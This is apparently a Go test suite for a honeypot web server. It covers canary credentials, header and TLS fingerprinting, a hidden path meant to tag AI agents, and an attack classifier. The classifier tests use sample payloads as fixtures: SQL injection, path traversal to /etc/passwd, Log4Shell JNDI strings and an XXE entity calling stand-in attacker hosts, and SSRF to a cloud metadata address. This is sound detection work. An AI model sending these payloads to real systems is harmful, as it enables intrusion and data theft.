package main

import (
	"bufio"
	"crypto/tls"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
)

// startHoneypot runs a real listener on loopback and returns its address.
func startHoneypot(t *testing.T, useTLS bool) (*Server, string) {
	t.Helper()
	dir := t.TempDir()
	cfg := &Config{DataDir: dir, Brand: "Test Portal", BaitDomain: "test.internal", TLSNames: []string{"portal.test.internal"}}
	store, err := OpenStore(dir, 100<<20, 100<<20)
	if err != nil {
		t.Fatal(err)
	}
	alerts := NewAlerter("")
	srv := &Server{cfg: cfg, store: store, can: NewCanaries([]byte("test-secret"), store, cfg), alerts: alerts, track: NewTracker()}
	hs, ln, err := srv.listenHTTP("127.0.0.1:0", useTLS)
	if err != nil {
		t.Fatal(err)
	}
	go hs.Serve(ln)
	t.Cleanup(func() {
		hs.Close()
		alerts.Close()
		store.Close()
	})
	return srv, ln.Addr().String()
}

func events(t *testing.T, srv *Server) []*Event {
	t.Helper()
	var out []*Event
	if err := readEvents(srv.cfg.DataDir, func(ev *Event) { e := *ev; out = append(out, &e) }); err != nil {
		t.Fatal(err)
	}
	return out
}

// waitEvent polls for an event, since a handler logs after its response is sent.
func waitEvent(t *testing.T, srv *Server, match func(*Event) bool) *Event {
	t.Helper()
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		for _, ev := range events(t, srv) {
			if match(ev) {
				return ev
			}
		}
		time.Sleep(20 * time.Millisecond)
	}
	t.Fatal("event not recorded")
	return nil
}

func TestHeaderOrderSurvivesKeepAlive(t *testing.T) {
	srv, addr := startHoneypot(t, false)
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	defer c.Close()
	r := bufio.NewReader(c)
	send := func(raw string) {
		t.Helper()
		if _, err := io.WriteString(c, raw); err != nil {
			t.Fatal(err)
		}
		resp, err := http.ReadResponse(r, nil)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
	send("POST /login HTTP/1.1\r\nHost: x\r\nX-Zeta: 1\r\nAccept: */*\r\nContent-Length: 27\r\nUser-Agent: sqlmap/1.8\r\n\r\nusername=admin&password=pw1")
	send("GET /robots.txt HTTP/1.1\r\nUser-Agent: curl/8.0\r\nHost: x\r\nAccept: */*\r\n\r\n")

	post := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "http" && ev.HTTP.URI == "/login" })
	if want := []string{"Host", "X-Zeta", "Accept", "Content-Length", "User-Agent"}; !slices.Equal(post.HTTP.HeaderOrder, want) {
		t.Errorf("POST header order = %v, want %v", post.HTTP.HeaderOrder, want)
	}
	if post.HTTP.Username != "admin" || post.HTTP.Password != "pw1" || post.HTTP.Status != 401 {
		t.Errorf("login capture = %q/%q status %d", post.HTTP.Username, post.HTTP.Password, post.HTTP.Status)
	}
	if !slices.Contains(post.Tags, "tool:sqlmap") || !slices.Contains(post.Tags, "login:attempt") {
		t.Errorf("POST tags = %v", post.Tags)
	}
	get := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "http" && ev.HTTP.URI == "/robots.txt" })
	if want := []string{"User-Agent", "Host", "Accept"}; !slices.Equal(get.HTTP.HeaderOrder, want) {
		t.Errorf("GET header order = %v, want %v (the body of the previous request must not confuse it)", get.HTTP.HeaderOrder, want)
	}
	if get.HTTP.HeaderFP == post.HTTP.HeaderFP {
		t.Error("different header orders share a fingerprint")
	}
}

func TestCanaryHarvestAndReuse(t *testing.T) {
	srv, addr := startHoneypot(t, false)
	base := "http://" + addr
	client := &http.Client{CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse }}
	get := func(path string, hdr ...string) (int, string, http.Header) {
		t.Helper()
		req, _ := http.NewRequest("GET", base+path, nil)
		for i := 0; i+1 < len(hdr); i += 2 {
			req.Header.Set(hdr[i], hdr[i+1])
		}
		resp, err := client.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		b, _ := io.ReadAll(resp.Body)
		return resp.StatusCode, string(b), resp.Header
	}

	if code, _, _ := get("/api/v1/users"); code != 401 {
		t.Fatalf("unauthenticated API = %d, want 401", code)
	}
	_, env, _ := get("/.env")
	token := regexp.MustCompile(`mop_live_[0-9a-f]{32}`).FindString(env)
	pass := regexp.MustCompile(`Mp-[A-Za-z0-9]{16}`).FindString(env)
	if token == "" || pass == "" {
		t.Fatalf("no canaries in .env:\n%s", env)
	}
	if got := srv.can.set("127.0.0.1"); got.APIToken != token || got.AdminPassword != pass {
		t.Fatal("planted values are not the ones derived for this source")
	}
	if other := srv.can.set("203.0.113.9"); other.APIToken == token {
		t.Fatal("two sources share a canary")
	}

	if code, body, _ := get("/api/v1/users?page=2", "Authorization", "Bearer "+token); code != 200 || !strings.Contains(body, `"page": 2`) {
		t.Fatalf("API with planted token = %d %s", code, body)
	}
	hit := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "canary_hit" && ev.Canary.Kind == "api_token" })
	if !hit.Canary.SameSource || hit.Canary.IssuedTo != "127.0.0.1" {
		t.Errorf("hit = %+v", hit.Canary)
	}

	resp, err := client.PostForm(base+"/login", url.Values{"username": {"svc-backup"}, "password": {pass}})
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusFound || len(resp.Cookies()) == 0 {
		t.Fatalf("login with planted password = %d", resp.StatusCode)
	}
	cookie := resp.Cookies()[0]
	if code, body, _ := get("/admin/settings", "Cookie", cookie.Name+"="+cookie.Value); code != 200 || !strings.Contains(body, "/c/") {
		t.Fatalf("admin page = %d", code)
	}
	if code, _, _ := get("/admin/settings"); code != http.StatusFound {
		t.Fatalf("admin page without a session = %d, want redirect", code)
	}

	// A canary issued to another address, used from here, is a pivot.
	other := srv.can.For("203.0.113.9")
	get("/c/" + other.URLToken)
	pivot := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "canary_hit" && !ev.Canary.SameSource })
	if pivot.Canary.IssuedTo != "203.0.113.9" || pivot.SrcIP != "127.0.0.1" {
		t.Errorf("pivot = %+v from %s", pivot.Canary, pivot.SrcIP)
	}

	// A fresh process recognises canaries issued before the restart.
	fresh := NewCanaries([]byte("test-secret"), srv.store, srv.cfg)
	if n, err := fresh.Replay(srv.cfg.DataDir); err != nil || n != 2 {
		t.Fatalf("replay = %d, %v", n, err)
	}
	if refs := fresh.Scan("x=" + token); len(refs) != 1 || refs[0].IP != "127.0.0.1" {
		t.Errorf("replayed scan = %v", refs)
	}

	report, err := buildReport(srv.cfg.DataDir)
	if err != nil {
		t.Fatal(err)
	}
	sr := report["127.0.0.1"]
	if sr == nil || sr.CanaryUsed["api_token"] == 0 || sr.PivotsFrom["203.0.113.9"] == 0 || !strings.Contains(sr.Assessment, "another address") {
		t.Errorf("report = %+v", sr)
	}
}

func TestProseOnlyHint(t *testing.T) {
	srv, addr := startHoneypot(t, false)
	resp, err := http.Get("http://" + addr + "/")
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	page := string(b)
	// The path must not be recoverable by a crawler: no literal occurrence.
	if strings.Contains(page, tellPath) || strings.Contains(page, "diag-") {
		t.Fatal("the hint path appears literally in the page")
	}
	if !strings.Contains(page, "Build "+buildVersion) || !strings.HasSuffix(tellPath, buildVersion[:4]) {
		t.Fatal("the hint cannot be solved from the page")
	}
	resp, err = http.Get("http://" + addr + tellPath)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	ev := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "http" && ev.HTTP.URI == tellPath })
	if !slices.Contains(ev.Tags, "llm:tell") {
		t.Errorf("tags = %v", ev.Tags)
	}
}

func TestTLSFingerprintAndNonHTTPProbe(t *testing.T) {
	srv, addr := startHoneypot(t, true)
	client := &http.Client{Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true, ServerName: "portal.test.internal"}}}
	resp, err := client.Get("https://" + addr + "/api/v1/health")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	ev := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "http" })
	if ev.TLS == nil || ev.TLS.JA3Hash == "" || ev.TLS.SNI != "portal.test.internal" {
		t.Errorf("tls = %+v", ev.TLS)
	}
	if len(ev.HTTP.HeaderOrder) == 0 {
		t.Error("no header order over TLS")
	}

	// Plain bytes on the TLS port: a service probe, not a request.
	c, err := net.Dial("tcp", addr)
	if err != nil {
		t.Fatal(err)
	}
	fmt.Fprint(c, "GET / HTTP/1.0\r\n\r\n")
	io.Copy(io.Discard, c)
	c.Close()
	probe := waitEvent(t, srv, func(ev *Event) bool { return ev.Kind == "conn" })
	if !strings.Contains(probe.Conn.Data, "GET / HTTP/1.0") || !slices.Contains(probe.Tags, "probe:non-http") {
		t.Errorf("probe = %+v tags %v", probe.Conn, probe.Tags)
	}
}

func TestClassify(t *testing.T) {
	for _, tc := range []struct {
		name, uri, ua, body string
		headers             map[string][]string
		tags, callbacks     []string
		ref                 string
	}{
		{name: "sqli double-encoded", uri: "/api/v1/search?q=1%2527%2520UNION%2520SELECT%2520null--", tags: []string{"attack:sqli"}},
		{name: "traversal", uri: "/download?file=..%2f..%2f..%2fetc%2fpasswd", tags: []string{"attack:traversal"}},
		{name: "log4shell in a header", uri: "/", headers: map[string][]string{"X-Api-Version": {"${jndi:ldap://c9abc.oast.fun/a}"}},
			tags: []string{"attack:log4shell", "oob-callback"}, callbacks: []string{"c9abc.oast.fun"}},
		{name: "blind ssrf", uri: "/fetch?url=http://198.51.100.7:8000/x", tags: []string{"oob-callback"}, callbacks: []string{"198.51.100.7"}},
		{name: "metadata ssrf", uri: "/fetch?url=http://169.254.169.254/latest/meta-data/", tags: []string{"attack:ssrf"}},
		{name: "scanner project URL in the User-Agent", uri: "/x", ua: "sqlmap/1.8.4#stable (https://sqlmap.org)",
			headers: map[string][]string{"User-Agent": {"sqlmap/1.8.4#stable (https://sqlmap.org)"}}, tags: []string{"tool:sqlmap"}},
		{name: "payload in the User-Agent", uri: "/x", ua: "${jndi:ldap://203.0.113.50:1389/a}",
			headers: map[string][]string{"User-Agent": {"${jndi:ldap://203.0.113.50:1389/a}"}}, tags: []string{"attack:log4shell", "oob-callback"}, callbacks: []string{"203.0.113.50"}},
		{name: "artex identity", uri: "/", ua: "ARTEX-Assessment/1.0 (engagement=FS-17)", tags: []string{"artex:assessment-ua"}, ref: "FS-17"},
		{name: "nuclei", uri: "/.env", ua: "Mozilla/5.0 (Nuclei - Open-source project)", tags: []string{"tool:nuclei", "recon:secrets-hunting"}},
		{name: "own host is not a callback", uri: "/x?next=http://portal.test.internal/home", headers: map[string][]string{"Referer": {"http://honeypot.example.net/"}}},
		{name: "xxe body", uri: "/api/v1/import", body: `<!DOCTYPE a [<!ENTITY x SYSTEM "http://evil.attacker.test/x.dtd">]>`, tags: []string{"attack:xxe", "oob-callback"}, callbacks: []string{"evil.attacker.test"}},
		{name: "plain browsing", uri: "/dashboard", ua: "Mozilla/5.0 (X11; Linux x86_64) Chrome/126.0"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := classify("GET", tc.uri, tc.ua, tc.headers, tc.body, "honeypot.example.net:8080", "portal.test.internal")
			for _, want := range tc.tags {
				if !slices.Contains(got.Tags, want) {
					t.Errorf("missing tag %q in %v", want, got.Tags)
				}
			}
			if len(tc.tags) == 0 && len(got.Tags) != 0 {
				t.Errorf("unexpected tags %v", got.Tags)
			}
			if !slices.Equal(got.Callbacks, tc.callbacks) {
				t.Errorf("callbacks = %v, want %v", got.Callbacks, tc.callbacks)
			}
			if got.Reference != tc.ref {
				t.Errorf("reference = %q, want %q", got.Reference, tc.ref)
			}
		})
	}
}

func TestStoreStopsAtCap(t *testing.T) {
	dir := t.TempDir()
	store, err := OpenStore(dir, 1<<20, 2000)
	if err != nil {
		t.Fatal(err)
	}
	defer store.Close()
	for i := 0; i < 100; i++ {
		store.Write(&Event{Kind: "http", SrcIP: "192.0.2.1", HTTP: &HTTPInfo{URI: strings.Repeat("a", 100)}})
	}
	if store.dropped.Load() == 0 || store.total > 2000 {
		t.Errorf("total = %d, dropped = %d: the cap did not hold", store.total, store.dropped.Load())
	}
}
